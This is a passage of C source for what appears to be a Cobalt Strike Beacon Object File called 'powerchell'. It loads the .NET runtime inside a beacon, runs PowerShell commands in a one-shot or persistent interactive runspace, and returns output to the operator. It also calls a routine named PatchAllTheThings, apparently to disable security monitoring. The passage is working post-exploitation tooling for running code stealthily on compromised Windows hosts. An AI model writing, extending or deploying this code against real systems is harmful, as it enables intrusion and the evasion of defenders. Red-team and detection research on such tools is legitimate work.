    CtxInit(&ctx->clr);
    VariantInitEmpty(&ctx->vtPowerShell);
    ctx->magic = POWERCHELL_CTX_MAGIC;
    ctx->patched = FALSE;

    if (!ClrInit(&ctx->clr))
    {
        FreePersistentCtx(ctx);
        return NULL;
    }

    if (!CreatePowerShellInstance(ctx->clr.pAppDomain, &ctx->vtPowerShell))
    {
        FreePersistentCtx(ctx);
        return NULL;
    }

    if (!ctx->patched)
    {
        PatchAllTheThings(ctx->clr.pAppDomain);
        ctx->patched = TRUE;
    }

    if (!BeaconAddValue(POWERCHELL_CTX_KEY, ctx))
    {
        FreePersistentCtx(ctx);
        return NULL;
    }

    return ctx;
}

static BOOL InteractiveExecute(LPCWSTR cmd, char** pOutUtf8)
{
    PERSISTENT_CTX* ctx = GetPersistentCtx();
    if (!ctx)
    {
        ctx = InitPersistentCtx();
        if (!ctx)
            return FALSE;
    }

    return ExecuteWithPowerShellInstance(ctx->clr.pAppDomain, ctx->vtPowerShell, cmd, pOutUtf8);
}

static void InteractiveStatus(void)
{
    PERSISTENT_CTX* ctx = GetPersistentCtx();
    if (ctx)
        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] interactive runspace: active");
    else
        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] interactive runspace: inactive");
}

static void InteractiveClose(void)
{
    PERSISTENT_CTX* ctx = GetPersistentCtx();
    if (!ctx)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] interactive runspace: none");
        return;
    }

    BeaconRemoveValue(POWERCHELL_CTX_KEY);
    FreePersistentCtx(ctx);
    BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] interactive runspace: closed");
}

void go(char* buffer, unsigned long length)
{
    datap parser;
    BeaconDataParse(&parser, buffer, length);

    char* mode = BeaconDataExtract(&parser, NULL);
    char* cmd = BeaconDataExtract(&parser, NULL);

    if (!mode)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Missing mode argument");
        return;
    }

    if (MSVCRT$strcmp(mode, "-interactive-status") == 0)
    {
        InteractiveStatus();
        return;
    }

    if (MSVCRT$strcmp(mode, "-interactive-close") == 0)
    {
        InteractiveClose();
        return;
    }

    if (MSVCRT$strcmp(mode, "-interactive") != 0 && MSVCRT$strcmp(mode, "-c") != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Unknown mode: %s", mode);
        return;
    }

    if (!cmd || MSVCRT$strlen(cmd) == 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] %s requires a command string", mode);
        return;
    }

    wchar_t* wcmd = NULL;
    if (!Utf8ToWide(cmd, &wcmd))
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] failed to convert cmd to wide");
        return;
    }

    char* out = NULL;
    BOOL ok = FALSE;

    if (MSVCRT$strcmp(mode, "-interactive") == 0)
    {
        ok = InteractiveExecute(wcmd, &out);
    }
    else
    {
        CLR_CONTEXT cc;
        CtxInit(&cc);

        if (!ClrInit(&cc))
        {
            BeaconPrintf(CALLBACK_ERROR, "[powerchell] CLR init failed");
            MSVCRT$free(wcmd);
            return;
        }

        ok = RunPowerShellCommand(cc.pAppDomain, wcmd, &out);
        CtxCleanup(&cc);
    }

    if (!ok)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] PowerShell execution failed");
        MSVCRT$free(wcmd);
        if (out) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, out);
        return;
    }

    if (out && MSVCRT$strlen(out) > 0)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "%s", out);
    }
    else
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] executed (no output captured yet)");
    }

    if (out) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, out);
    MSVCRT$free(wcmd);
}
